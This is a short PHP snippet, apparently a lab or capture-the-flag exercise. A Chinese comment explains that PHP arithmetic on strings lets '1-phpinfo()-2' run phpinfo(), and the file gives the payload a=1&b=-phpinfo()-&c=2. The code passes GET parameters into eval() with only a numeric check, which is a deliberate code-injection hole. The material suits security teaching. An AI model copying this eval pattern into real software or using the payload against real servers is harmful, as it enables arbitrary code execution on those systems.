<?php
// 8.10.2 PHP数字可与字符做运算：1-phpinfo()-2 可成功执行phpinfo
// Payload: a=1&b=-phpinfo()-&c=2
$a = (String)$_GET['a'];
$b = (String)$_GET['b'];
$c = (String)$_GET['c'];
if(is_numeric($a) && is_numeric($c)){
    echo "$a$b$c = ".$code;
    $code =  eval("return $a$b$c;");
}

?>
